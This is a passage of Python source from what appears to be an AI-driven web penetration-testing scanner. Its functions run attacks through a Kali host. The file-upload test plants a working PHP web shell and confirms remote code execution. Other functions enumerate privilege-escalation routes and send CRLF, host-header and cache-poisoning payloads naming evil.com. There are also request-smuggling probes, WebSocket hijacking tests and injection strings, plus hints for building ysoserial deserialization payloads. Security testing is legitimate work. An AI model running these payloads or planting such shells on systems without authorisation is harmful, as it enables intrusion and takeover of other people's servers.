        if not raw.strip() or "Permission denied" in raw or "Connection refused" in raw:
            return False, f"[privesc_enum] could not enumerate {ref} (auth failed / unreachable via Kali):\n{raw[:300]}"
        low = raw.lower()
        flags = []
        if "nopasswd" in low:
            flags.append("sudo NOPASSWD entry -> check GTFOBins for the allowed binary")
        for b in ("find", "nmap", "vim", "less", "awk", "env", "python", "python3", "perl",
                  "bash", "cp", "tar", "nano", "man", "docker", "gdb", "base64", "cat"):
            if re.search(rf"/{b}\b", raw.split("== caps ==")[0].split("== SUID ==")[-1] if "== SUID ==" in raw else ""):
                flags.append(f"SUID {b} -> likely GTFOBins root")
        if "cap_setuid" in low:
            flags.append("cap_setuid capability -> instant root (python/perl os.setuid)")
        if "cap_dac_read_search" in low or "cap_dac_override" in low:
            flags.append("cap_dac_* capability -> read/overwrite protected files")
        head = ("[privesc_enum] RED FLAGS: " + "; ".join(dict.fromkeys(flags))
                if flags else "[privesc_enum] no obvious quick-win; review the full sweep below.")
        return True, head + "\n\n" + self._truncate(raw, 3000)

    def _tool_file_upload_test(self, args: dict) -> tuple[bool, str]:
        """Test file upload AND close the loop: upload a PHP web shell with a unique command canary,
        then LOCATE the stored file and execute a command to CONFIRM RCE. The `_EXEC` canary can
        only appear in the response if the server actually ran system() — so no false positives from
        the file being served as text."""
        import uuid as _uuid
        from urllib.parse import urlparse, urljoin
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        field_name = args.get("field", "file")
        cookie = self._get_cookie_flag()
        auth = self._get_auth_header_flags()
        tag = _uuid.uuid4().hex[:10]
        canary = "RCE" + tag                       # appears if the PHP echo runs
        exec_canary = canary + "EXEC"              # appears ONLY if system() ran the injected cmd
        shell_body = f"<?php echo '{canary}'; if(isset($_GET['c'])) system($_GET['c']); ?>"

        tests = [
            (f"z{tag}.php", shell_body, "application/x-php"),
            (f"z{tag}.phtml", shell_body, "application/x-php"),
            (f"z{tag}.php.jpg", shell_body, "image/jpeg"),
            (f"z{tag}.pHp", shell_body, "image/jpeg"),
            (".htaccess", "AddType application/x-httpd-php .jpg", "text/plain"),
        ]
        results, uploaded = [], []
        for filename, content, mime in tests:
            out, err, code = self._ssh(
                f"curl -s -X POST {self._sanitize_shell_arg(url)} "
                f"-F {self._sanitize_shell_arg(f'{field_name}=@-;filename={filename};type={mime}')} "
                f"<<< {self._sanitize_shell_arg(content)}{cookie}{auth} 2>/dev/null | head -c 800",
                timeout=20)
            resp = out or err or ""
            accepted = any(k in resp.lower() for k in ("success", "upload", "complete", "saved")) or filename in resp
            results.append(f"[{'!' if accepted else '*'}] {filename} ({mime}) -> {resp[:120]}")
            if filename.lower().endswith((".php", ".phtml", ".php.jpg")):
                uploaded.append((filename, resp))

        # LOCATE + EXECUTE the shell to confirm RCE
        p = urlparse(url)
        root = f"{p.scheme}://{p.netloc}"
        dirs = [url.rsplit("/", 1)[0] + "/"] + [f"{root}/{d}/" for d in
                ("uploads", "upload", "files", "file", "images", "img", "media",
                 "attachments", "data", "userfiles", "assets")]
        # honor any absolute path the upload response revealed
        for _fn, _resp in uploaded:
            m = re.search(r"(https?://[^\s\"'<>]+?" + re.escape(_fn) + r")", _resp or "")
            if m:
                dirs.insert(0, m.group(1).rsplit("/", 1)[0] + "/")
        attempts = 0
        for filename, _resp in uploaded:
            for d in list(dict.fromkeys(dirs)):
                if attempts >= 18:
                    break
                attempts += 1
                shell_url = urljoin(d, filename)
                out, _e, _c = self._ssh(
                    f"curl -s -m 12 {self._sanitize_shell_arg(shell_url + '?c=echo ' + exec_canary)}"
                    f"{cookie}{auth} 2>/dev/null | head -c 400", timeout=15)
                body = out or ""
                if exec_canary in body:
                    return True, (f"[!!!] REMOTE CODE EXECUTION via file upload — the uploaded PHP shell "
                                  f"ran an OS command.\nShell: {shell_url}\nProof: 'echo {exec_canary}' "
                                  f"executed and returned. Run commands with ?c=<cmd>.")
                if canary in body and "<?php" not in body.lower() and "echo '" not in body:
                    return True, (f"[!!!] PHP CODE EXECUTION via file upload — the uploaded PHP was served "
                                  f"and EXECUTED (echo canary fired, source not shown).\nShell: {shell_url}\n"
                                  f"Add ?c=<cmd> for OS command execution.")
        return True, ("[*] File upload tested; no confirmed RCE (shell not located/executed — try a "
                      f"different field/dir).\n" + "\n".join(results))

    # -- H12: HTTP Method Testing --
    def _tool_http_methods_test(self, args: dict) -> tuple[bool, str]:
        """Test for dangerous HTTP methods."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "TRACE", "HEAD", "CONNECT"]
        
        results = []
        dangerous_found = []
        for method in methods:
            out, err, code = self._ssh(
                f"curl -s -o /dev/null -w '%{{http_code}}' -X {method} {self._sanitize_shell_arg(url)} 2>/dev/null",
                timeout=10)
            status = (out or err or "").strip()
            results.append(f"  {method}: {status}")
            if method in ("PUT", "DELETE", "TRACE", "CONNECT") and status in ("200", "201", "204", "405") and status != "405":
                dangerous_found.append(f"{method}={status}")
        
        # Also check OPTIONS for allowed methods
        out, err, code = self._ssh(
            f"curl -s -I -X OPTIONS {self._sanitize_shell_arg(url)} 2>/dev/null | grep -i 'allow'", timeout=10)
        if out:
            results.append(f"  Allow header: {out.strip()}")
        
        if dangerous_found:
            results.insert(0, f"[!] DANGEROUS METHODS ENABLED: {', '.join(dangerous_found)}")
        else:
            results.insert(0, "[*] No dangerous methods detected.")
        
        return True, "\n".join(results)

    # -- H12b: HTTP/2 Fingerprint --
    def _tool_http2_check(self, args: dict) -> tuple[bool, str]:
        """Check HTTP/2 support and detect protocol-level security issues."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        results = []

        # Check HTTP/2 support
        h2_supported = self._detect_http2(url)
        if h2_supported:
            results.append("[*] HTTP/2 SUPPORTED - enabling --http2 for all subsequent requests")
        else:
            results.append("[*] HTTP/2 not supported, using HTTP/1.1")

        # Check ALPN negotiation
        out, _, _ = self._ssh(
            f"curl -v --http2 {self._sanitize_shell_arg(url)} 2>&1 | grep -i 'ALPN\\|protocol\\|HTTP/'",
            timeout=15)
        if out:
            for line in out.strip().split("\n")[:5]:
                results.append(f"  {line.strip()}")

        # HTTP/2 specific: check for h2c (cleartext upgrade) support - potential downgrade
        out2, _, _ = self._ssh(
            f"curl -s --http2 -o /dev/null -w '%{{http_version}}' http://{url.split('//')[1] if '//' in url else url} 2>/dev/null",
            timeout=10)
        if out2 and out2.strip() == "2":
            results.append("[!] h2c (HTTP/2 cleartext) supported - potential downgrade attack vector!")

        return True, "\n".join(results)

    # -- H13: CRLF Injection Testing --
    def _tool_crlf_test(self, args: dict) -> tuple[bool, str]:
        """Test for CRLF injection."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "")
        payloads = [
            "%0d%0aInjected-Header:CRLF-Test",
            "%0d%0a%0d%0a<script>alert(1)</script>",
            "\\r\\nX-Injected: true",
        ]
        
        results = []
        import urllib.parse
        for payload in payloads:
            if param:
                test_url = f"{url}?{param}={payload}" if "?" not in url else f"{url}&{param}={payload}"
            else:
                test_url = f"{url}/{payload}"
            
            out, err, code = self._ssh(
                f"curl -s -I {self._sanitize_shell_arg(test_url)} 2>/dev/null", timeout=15)
            resp = out or err or ""
            if "injected-header" in resp.lower() or "x-injected" in resp.lower() or "crlf-test" in resp.lower():
                results.append(f"[!!!] CRLF INJECTION CONFIRMED!")
                results.append(f"  Payload: {payload}")
                results.append(resp)
                return True, "\n".join(results)
        
        return True, "[*] CRLF injection not detected."

    # -- H14: Host Header Injection Testing --
    def _tool_host_header_test(self, args: dict) -> tuple[bool, str]:
        """Test for host header injection."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        evil_hosts = ["evil.com", "127.0.0.1", "localhost", "169.254.169.254"]
        
        results = []
        for evil_host in evil_hosts:
            out, err, code = self._ssh(
                f"curl -s -H 'Host: {evil_host}' -H 'X-Forwarded-Host: {evil_host}' {self._sanitize_shell_arg(url)} 2>/dev/null | head -100",
                timeout=15)
            resp = out or err or ""
            if evil_host in resp and evil_host != "127.0.0.1":
                results.append(f"[!] HOST HEADER REFLECTED: {evil_host}")
                results.append(resp[:500])
        
        # Password reset poisoning test
        out, err, code = self._ssh(
            f"curl -s -I -H 'Host: evil.com' {self._sanitize_shell_arg(url)} 2>/dev/null", timeout=15)
        resp = out or err or ""
        if "evil.com" in resp:
            results.append("[!!!] Host header value reflected in response headers - potential password reset poisoning!")
        
        return True, "\n".join(results) if results else "[*] No host header injection detected."

    # -- H6: HTTP Request Smuggling --
    @staticmethod
    def _smuggle_verdict(timings: dict, min_delay: int = 5000) -> list:
        """Return [(vector, delta_ms)] for smuggling probes that hung >= min_delay beyond the
        keep-alive CONTROL/baseline. The control absorbs normal keep-alive wait, so only a
        smuggling-specific hang (the back-end blocking on un-sent body bytes) survives the
        differential — this is what avoids the keep-alive false positive."""
        refs = [v for k, v in timings.items() if k in ("CTRL", "BASE")]
        ref = max(refs) if refs else 0
        out = []
        for vec in ("CLTE", "TECL", "TETE"):
            t = timings.get(vec)
            if t is not None and (t - ref) >= min_delay:
                out.append((vec, t - ref))
        return out

    def _tool_smuggling_test(self, args: dict) -> tuple[bool, str]:
        """HTTP request smuggling — multi-vector, timing-differential. Sends CL.TE, TE.CL and an
        obfuscated TE.TE probe plus a keep-alive CONTROL, timing each with nc. A back-end that
        disagrees with the front-end on the body length blocks waiting for bytes, so the vulnerable
        vector hangs well beyond the control (which already absorbs keep-alive wait). This replaces
        the old single 'inconclusive' probe. Cleartext HTTP only (TLS needs a TLS-aware client)."""
        from urllib.parse import urlparse
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        pu = urlparse(url)
        host = self._sanitize_shell_arg((pu.hostname or "").strip())
        if not host:
            return False, "ERROR: invalid host"
        port = pu.port or (443 if pu.scheme == "https" else 80)
        tls_note = ""
        if pu.scheme == "https" or port == 443:
            tls_note = ("\n[!] HTTPS target — this nc probe speaks cleartext; confirm over 443 with a "
                        "TLS-aware smuggler (or Burp).")
        # Connection: close on EVERY probe is critical to the measurement: nc idles until the socket
        # closes, so under HTTP/1.1 keep-alive a well-formed request would linger to the -w cap and
        # flatten the timing differential (a real false negative — most servers keep-alive). With
        # close, a non-hanging request returns fast (the server closes right after responding) while a
        # genuinely smuggled vector still BLOCKS the back-end on un-sent body bytes -> only real
        # smuggling produces the delay, and a non-vulnerable server yields no differential (no FP).
        H = f"Host: {host}\\r\\nConnection: close"
        payloads = {
            # control: a well-formed POST -> returns fast; the baseline to subtract out.
            "CTRL": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 4\\r\\n\\r\\ntest",
            "CLTE": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 4\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n1\\r\\nA\\r\\nX",
            "TECL": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nX",
            "TETE": f"POST / HTTP/1.1\\r\\n{H}\\r\\nContent-Length: 4\\r\\nTransfer-Encoding: chunked\\r\\nTransfer-Encoding: xchunked\\r\\n\\r\\n1\\r\\nA\\r\\nX",
        }
        cmds = [f's=$(date +%s%3N); printf \'{pl}\' | timeout 20 nc -w 15 {host} {port} >/dev/null 2>&1; '
                f'e=$(date +%s%3N); echo "{name} $((e-s))"' for name, pl in payloads.items()]
        out, err, code = self._ssh(" ; ".join(cmds), timeout=100)
        timings = {}
        for ln in (out or "").splitlines():
            p = ln.split()
            if len(p) == 2 and p[1].lstrip("-").isdigit():
                timings[p[0]] = int(p[1])
        if not timings:
            return False, f"[smuggling] no timing data (nc/date unavailable or host unreachable). {(err or '')[:200]}"
        vulns = self._smuggle_verdict(timings)
        lines = ["[smuggling] timings(ms): " + ", ".join(f"{k}={v}" for k, v in timings.items()) + tls_note]
        if vulns:
            names = {"CLTE": "CL.TE", "TECL": "TE.CL", "TETE": "TE.TE (obfuscated)"}
            for vec, delta in vulns:
                lines.append(f"[!] LIKELY {names[vec]} request smuggling: the probe hung +{delta}ms beyond "
                             "the keep-alive control — the back-end waited for smuggled body bytes. "
                             "Confirm with a pipelined follow-up request.")
            return True, "\n".join(lines)
        lines.append("[*] No timing-differential smuggling signal across CL.TE / TE.CL / TE.TE.")
        return False, "\n".join(lines)

    # -- H7: Subdomain Takeover --
    def _tool_subdomain_takeover_test(self, args: dict) -> tuple[bool, str]:
        """Test for subdomain takeover via dangling CNAME."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        
        out, err, code = self._ssh(
            f"dig CNAME {target} +short 2>/dev/null && "
            f"host {target} 2>/dev/null",
            timeout=30)
        
        result = out or err or ""
        takeover_indicators = [
            "nxdomain", "no such host", "not found",
            "herokucdn.com", "herokuapp.com", "github.io",
            "s3.amazonaws.com", "cloudfront.net",
            "azurewebsites.net", "trafficmanager.net",
            "shopify.com", "fastly.net", "ghost.io",
            "pantheon.io", "bitbucket.io", "surge.sh",
        ]
        
        results = [f"DNS for {target}:", result[:500]]
        cnames = [l.strip() for l in result.split("\n") if l.strip() and not l.startswith(";")]
        
        for cname in cnames:
            for indicator in takeover_indicators:
                if indicator in cname.lower():
                    results.append(f"[!] POTENTIAL SUBDOMAIN TAKEOVER: {target} -> {cname}")
                    results.append(f"  Service: {indicator}")
        
        return True, "\n".join(results)

    # -- H8: Cloud Misconfiguration Testing --
    def _tool_cloud_enum(self, args: dict) -> tuple[bool, str]:
        """Test for cloud misconfigurations (S3, Azure, GCP)."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        domain = self._sanitize_shell_arg(target.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0])
        company = domain.split(".")[0]
        
        results = []
        # S3 bucket enumeration
        s3_names = [company, f"{company}-backup", f"{company}-dev", f"{company}-prod",
                    f"{company}-staging", f"{company}-assets", f"{company}-uploads"]
        
        for name in s3_names:
            out, err, code = self._ssh(
                f"curl -s -o /dev/null -w '%{{http_code}}' 'https://{name}.s3.amazonaws.com' 2>/dev/null",
                timeout=10)
            status = (out or err or "").strip()
            if status in ("200", "403"):
                results.append(f"[!] S3 bucket exists: {name}.s3.amazonaws.com (HTTP {status})")
                if status == "200":
                    results.append(f"  [!!!] PUBLICLY ACCESSIBLE!")
        
        # Azure blob
        out, err, code = self._ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' 'https://{company}.blob.core.windows.net' 2>/dev/null",
            timeout=10)
        status = (out or err or "").strip()
        if status != "000" and status != "":
            results.append(f"[*] Azure blob check: {company}.blob.core.windows.net (HTTP {status})")
        
        # GCP bucket
        out, err, code = self._ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' 'https://storage.googleapis.com/{company}' 2>/dev/null",
            timeout=10)
        status = (out or err or "").strip()
        if status in ("200", "403"):
            results.append(f"[!] GCP bucket exists: {company} (HTTP {status})")
        
        return True, "\n".join(results) if results else "[*] No cloud storage found."

    # -- H10: WebSocket Testing --
    def _tool_websocket_test(self, args: dict) -> tuple[bool, str]:
        """Test WebSocket endpoints for security issues with real connection testing."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        ws_url = url.replace("http://", "ws://").replace("https://", "wss://")
        safe_url = self._sanitize_shell_arg(url)
        safe_ws_url = self._sanitize_shell_arg(ws_url)
        results = []

        # Phase 1: HTTP upgrade handshake check
        out, err, code = self._ssh(
            f"curl -s -i -H 'Upgrade: websocket' -H 'Connection: Upgrade' "
            f"-H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
            f"-H 'Sec-WebSocket-Version: 13' {safe_url} 2>/dev/null | head -30",
            timeout=15)

        resp = out or err or ""
        ws_active = "101" in resp or "switching protocols" in resp.lower()

        if not ws_active:
            results.append("[*] No WebSocket upgrade response via curl.")
            # Try common WS paths
            from urllib.parse import urlparse
            parsed = urlparse(url)
            base = f"{parsed.scheme}://{parsed.netloc}"
            for path in ["/ws", "/websocket", "/socket.io/?EIO=4&transport=websocket", "/cable"]:
                probe_url = self._sanitize_shell_arg(base + path)
                o, _, c = self._ssh(
                    f"curl -s -o /dev/null -w '%{{http_code}}' -H 'Upgrade: websocket' "
                    f"-H 'Connection: Upgrade' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
                    f"-H 'Sec-WebSocket-Version: 13' {probe_url} 2>/dev/null",
                    timeout=10)
                if o and o.strip() == "101":
                    ws_active = True
                    ws_url = base.replace("http://", "ws://").replace("https://", "wss://") + path
                    safe_ws_url = self._sanitize_shell_arg(ws_url)
                    results.append(f"[!] WebSocket discovered at {ws_url}")
                    break
            if not ws_active:
                return True, "\n".join(results) if results else "[*] No WebSocket endpoints found."
        else:
            results.append(f"[!] WebSocket endpoint active at {url}")

        # Phase 2: CSWSH (Cross-Site WebSocket Hijacking)
        out2, _, _ = self._ssh(
            f"curl -s -i -H 'Upgrade: websocket' -H 'Connection: Upgrade' "
            f"-H 'Origin: https://evil.com' "
            f"-H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
            f"-H 'Sec-WebSocket-Version: 13' {safe_url} 2>/dev/null | head -30",
            timeout=15)
        resp2 = out2 or ""
        if "101" in resp2:
            results.append("[!!!] CSWSH VULNERABLE - WebSocket accepts cross-origin connections!")
        else:
            results.append("[+] Origin validation appears enforced (CSWSH not trivially exploitable)")

        # Phase 3: Real WebSocket connection + message injection via websocat
        has_websocat, _, _ = self._ssh("which websocat 2>/dev/null", timeout=5)
        if has_websocat and has_websocat.strip():
            # Send XSS/SQLi probe messages
            injection_payloads = [
                '<img src=x onerror=alert(1)>',
                "' OR 1=1 --",
                '{"__proto__":{"polluted":true}}',
                '../../../etc/passwd',
            ]
            for payload in injection_payloads:
                safe_payload = self._sanitize_shell_arg(payload)
                o, _, c = self._ssh(
                    f"echo {safe_payload} | timeout 5 websocat -n1 {safe_ws_url} 2>&1 | head -20",
                    timeout=10)
                resp_msg = o or ""
                if resp_msg.strip():
                    results.append(f"[*] WS response to injection probe: {resp_msg.strip()[:200]}")
                    if payload in resp_msg:
                        results.append(f"[!!!] WebSocket REFLECTS payload without sanitization: {payload[:60]}")
        else:
            # Fallback: Python one-liner for basic WS connect test
            py_script = (
                "import asyncio,websockets;"
                f"asyncio.run((lambda:websockets.connect('{ws_url}').__aenter__())())"
            )
            # Just test connectivity, don't run injection via python eval
            results.append("[*] websocat not found - skipping real WS message injection tests")

        # Phase 4: Check for insecure ws:// (non-TLS)
        if ws_url.startswith("ws://"):
            results.append("[!] WebSocket uses unencrypted ws:// - upgrade to wss://")

        return True, "\n".join(results)

    # -- H11: Race Condition Testing --
    def _tool_race_condition_test(self, args: dict) -> tuple[bool, str]:
        """Test for race condition vulnerabilities using HTTP/2 single-packet attack and concurrent requests."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        method = args.get("method", "GET")
        data = args.get("data", "")
        count = args.get("count", 10)
        cookie = self._get_cookie_flag()
        auth = self._get_auth_header_flags()
        safe_count = int(count)

        results = []

        # Strategy 1: HTTP/2 single-packet attack (most reliable for race conditions)
        # All requests sent in a single TCP packet via HTTP/2 multiplexing
        h2_check, _, _ = self._ssh(f"curl -s --http2 -o /dev/null -w '%{{http_version}}' {self._sanitize_shell_arg(url)} 2>/dev/null", timeout=10)
        h2_supported = h2_check and h2_check.strip() == "2"

        if h2_supported:
            results.append("[*] HTTP/2 supported - using single-packet attack technique")
            # Build parallel curl with --http2 for true single-packet
            parallel_args = []
            for i in range(safe_count):
                if method.upper() == "POST" and data:
                    parallel_args.append(f"curl -s --http2 -o /dev/null -w '%{{http_code}}\\n' -X POST -d {self._sanitize_shell_arg(data)} {self._sanitize_shell_arg(url)}{cookie}{auth}")
                else:
                    parallel_args.append(f"curl -s --http2 -o /dev/null -w '%{{http_code}}\\n' {self._sanitize_shell_arg(url)}{cookie}{auth}")
            # Use GNU parallel for truly simultaneous dispatch if available
            cmd = " & ".join(parallel_args) + "; wait"
            out, err, code = self._ssh(cmd, timeout=30)
        else:
            results.append("[*] HTTP/2 not supported - using HTTP/1.1 concurrent background requests")
            if method.upper() == "POST" and data:
                cmd = f"for i in $(seq 1 {safe_count}); do curl -s -o /dev/null -w '%{{http_code}}\\n' -X POST -d {self._sanitize_shell_arg(data)} {self._sanitize_shell_arg(url)}{cookie}{auth} & done; wait"
            else:
                cmd = f"for i in $(seq 1 {safe_count}); do curl -s -o /dev/null -w '%{{http_code}}\\n' {self._sanitize_shell_arg(url)}{cookie}{auth} & done; wait"
            out, err, code = self._ssh(cmd, timeout=30)

        resp = out or err or ""
        status_codes = [l.strip() for l in resp.split("\n") if l.strip()]
        results.append(f"[*] Sent {safe_count} concurrent requests to {url}")
        results.append(f"  Responses: {', '.join(status_codes[:20])}")

        unique = set(status_codes)
        if len(unique) > 2:
            results.append("[!] INCONSISTENT responses - possible race condition!")

        # Strategy 2: Check response body differences (TOCTOU detection)
        if method.upper() == "GET":
            bodies = []
            for i in range(min(3, safe_count)):
                bout, _, _ = self._ssh(
                    f"curl -s {self._sanitize_shell_arg(url)}{cookie}{auth} 2>/dev/null | md5sum",
                    timeout=10)
                bodies.append((bout or "").strip())
            unique_bodies = set(bodies)
            if len(unique_bodies) > 1:
                results.append("[!] Response body varies between identical requests - TOCTOU race condition likely!")

        return True, "\n".join(results)

    # -- H17: Deserialization Testing --
    def _tool_deserialization_test(self, args: dict) -> tuple[bool, str]:
        """Test for insecure deserialization. For .NET ViewState this ACTUALLY probes MAC
        validation by POSTing a tampered ViewState — instead of the old always-true string
        check ("MAC" not in html), which flagged RCE on every ASP.NET page (a false positive:
        an enabled MAC rejects tampering, so the vuln is NOT exploitable without the key)."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        results = []
        out, err, code = self._ssh(
            f"curl -s -i {self._sanitize_shell_arg(url)} 2>/dev/null | head -c 12000", timeout=15)
        resp = out or err or ""
        low = resp.lower()

        # Language-agnostic serialized-blob indicators (these are genuinely suspicious).
        for pat, msg in {
            "ro0ab": "Java serialization blob (rO0AB) — try ysoserial gadget chains.",
            "aced0005": "Java serialization blob (hex aced0005) — try ysoserial.",
            'o:8:"': "PHP serialized object — try phpggc gadget chains.",
            "__reduce__": "Python pickle __reduce__ — pickle RCE likely if you control the blob.",
        }.items():
            if pat in low:
                results.append(f"[!] {msg}")

        # .NET ViewState — determine MAC on/off by TAMPERING, not by guessing.
        m = re.search(r'__VIEWSTATE"[^>]*value="([^"]+)"', resp)
        if "__viewstate" in low and m:
            vs = m.group(1)
            tampered = (vs[:-4] + "AAAA") if len(vs) > 8 else (vs + "AAAA")
            post_out, _pe, _pc = self._ssh(
                "curl -s -i -m 15 -X POST --data-urlencode "
                f"'__VIEWSTATE={tampered}' {self._sanitize_shell_arg(url)} 2>/dev/null | head -c 4000",
                timeout=20)
            pr = (post_out or "").lower()
            # MAC-specific rejection => MAC is ON (secure). Generic titles alone are ambiguous.
            mac_on = any(s in pr for s in (
                "macvalidationerror", "validation of viewstate mac failed", "viewstate mac"))
            if mac_on:
                results.append("[i] .NET ViewState present, but MAC validation is ENABLED "
                               "(the tampered ViewState was rejected) — NOT exploitable for RCE "
                               "without the machineKey. Informational only, not critical.")
            else:
                results.append("[!] .NET ViewState present and NO MAC-validation error was seen on "
                               "tampering — MAC may be disabled. VERIFY MANUALLY before claiming RCE: "
                               "if MAC is off, craft a payload with ysoserial.net "
                               "(-p ViewState -g TypeConfuseDelegate -c \"<cmd>\" --generator=<gen>) "
                               "and POST it as __VIEWSTATE. Do not report RCE without a working payload.")

        # If a serialized blob was detected, report which gadget generators are actually installed on
        # Kali so the operator/LLM can craft a working payload immediately (ysoserial for Java,
        # ysoserial.net for ViewState, phpggc for PHP). Auto-firing an RCE gadget is intentionally
        # left manual — the gadget chain and injection point are app-specific and high-impact.
        if results:
            tools_out, _te, _tc = self._ssh(
                "for t in ysoserial phpggc ysoserial.net; do command -v $t >/dev/null 2>&1 && echo $t; done; "
                "ls /usr/share/ysoserial* /opt/ysoserial* /opt/phpggc* 2>/dev/null | head -3", timeout=12)
            avail = (tools_out or "").strip()
            if avail:
                results.append(f"[+] gadget generators available on Kali: {avail.replace(chr(10), ', ')}")
            else:
                results.append("[i] no gadget generator found on Kali — install ysoserial / phpggc "
                               "(or ysoserial.net for ViewState) to craft a working payload.")

        return True, "\n".join(results) if results else "[*] No deserialization indicators found."

    # -- M1: Cache Poisoning Testing --
    def _tool_cache_poison_test(self, args: dict) -> tuple[bool, str]:
        """Test for web cache poisoning."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        
        # Test unkeyed headers
        headers_to_test = [
            ("X-Forwarded-Host", "evil.com"),
            ("X-Original-URL", "/admin"),
            ("X-Rewrite-URL", "/admin"),
            ("X-Forwarded-Scheme", "nothttps"),
        ]
        
        results = []
        for header, value in headers_to_test:
            out, err, code = self._ssh(
                f"curl -s -H '{header}: {value}' {self._sanitize_shell_arg(url)} 2>/dev/null | head -100",
                timeout=15)
            resp = out or err or ""
            if value in resp:
                results.append(f"[!] CACHE POISONING VECTOR: {header} value reflected!")
                results.append(f"  Header: {header}: {value}")
                results.append(f"  Reflected in: {resp[:200]}")
        
        return True, "\n".join(results) if results else "[*] No cache poisoning vectors detected."

    # -- M6: Rate Limiting Testing --
    def _tool_rate_limit_test(self, args: dict) -> tuple[bool, str]:
        """Test if rate limiting is implemented."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        count = args.get("count", 30)
        cookie = self._get_cookie_flag()
        
        safe_count = int(count)
        out, err, code = self._ssh(
            f"for i in $(seq 1 {safe_count}); do curl -s -o /dev/null -w '%{{http_code}}\\n' {self._sanitize_shell_arg(url)}{cookie} 2>/dev/null; done",
            timeout=60)
        
        resp = out or err or ""
        status_codes = [l.strip() for l in resp.split("\n") if l.strip()]
        
        results = [f"[*] Sent {count} requests to {url}"]
        code_counts = {}
        for sc in status_codes:
            code_counts[sc] = code_counts.get(sc, 0) + 1
        
        for sc, cnt in sorted(code_counts.items()):
            results.append(f"  HTTP {sc}: {cnt}x")
        
        if "429" in code_counts:
            results.append("[*] Rate limiting IS implemented (429 returned).")
        elif all(sc == "200" for sc in status_codes):
            results.append("[!] NO RATE LIMITING detected - all requests returned 200!")
        
        return True, "\n".join(results)

    # -- M7: Clickjacking Test --
    def _tool_clickjacking_test(self, args: dict) -> tuple[bool, str]:
        """Test for clickjacking vulnerability."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(f"curl -s -I {self._sanitize_shell_arg(url)} 2>/dev/null", timeout=15)
        resp = out or err or ""
        
        results = []
        has_xfo = "x-frame-options" in resp.lower()
        has_csp_fa = "frame-ancestors" in resp.lower()
        
        if not has_xfo and not has_csp_fa:
            results.append("[!!!] CLICKJACKING VULNERABLE - No X-Frame-Options or CSP frame-ancestors!")
            results.append("[*] PoC: <iframe src='" + url + "' width='100%' height='500'></iframe>")
        elif has_xfo:
            for line in resp.split("\n"):
                if "x-frame-options" in line.lower():
                    results.append(f"[*] X-Frame-Options: {line.strip()}")
        if has_csp_fa:
            results.append("[*] CSP frame-ancestors present.")
        
        return True, "\n".join(results) if results else "[*] Clickjacking check done."

    # -- H2: JavaScript Analysis --
    def _tool_js_analyze(self, args: dict) -> tuple[bool, str]:
        """Rich JavaScript security analysis (wires the previously-orphaned JSAnalyzerTool): discovers
        JS files, extracts endpoints + secrets, maps DOM-XSS sinks (with source-nearby / high-risk),
        risky postMessage handlers and SPA routes, and flags exposed source maps. It also DEOBFUSCATES
        packed (p,a,c,k,e,d) and minified bundles before scanning, so secrets/endpoints hidden in
        obfuscated code surface. In-process via requests (no fragile curl-subprocess dependency)."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        try:
            from agenticscanner.tools.js_analyzer import JSAnalyzerTool
            import requests as _rq
        except Exception as e:
            return False, f"js analyzer unavailable: {e}"
        try:
            _jb = __import__("jsbeautifier")
        except Exception:
            _jb = None
        jsa = JSAnalyzerTool()
        sess = _rq.Session()
        sess.headers["User-Agent"] = "Mozilla/5.0 (AgenticScanner js_analyze)"
        try:
            page = sess.get(url, timeout=15, verify=False).text
        except Exception as e:
            return False, f"[js] page fetch failed: {e}"
        try:
            js_urls = (jsa._extract_js_urls(page, url) or {}).get("js_urls", [])
        except Exception:
            js_urls = []
        secrets, endpoints, sinks, routes, pmsg, smaps, deobfd = [], [], [], set(), [], [], []
        for ju in js_urls[:12]:
            try:
                content = sess.get(ju, timeout=15, verify=False).text
            except Exception:
                continue
            fn = ju.split("/")[-1][:40]
            scan, tag = content, ""
            if "eval(function(p,a,c,k,e" in content:
                scan, tag = self._unpack_packed(content), " (unpacked)"
                deobfd.append(fn)
            elif _jb and content and content.count("\n") < max(1, len(content) // 400):
                try:
                    scan, tag = _jb.beautify(content), " (beautified)"
                    deobfd.append(fn)
                except Exception:
                    pass
            try:
                for s in jsa._scan_secrets(scan):
                    secrets.append(f"{s.get('type', 'secret')}: "
                                   f"{(s.get('preview') or s.get('value') or '')[:40]} in {fn}{tag}")
                endpoints.extend(jsa._extract_endpoints(scan))
                for d in jsa._find_dom_xss(scan):
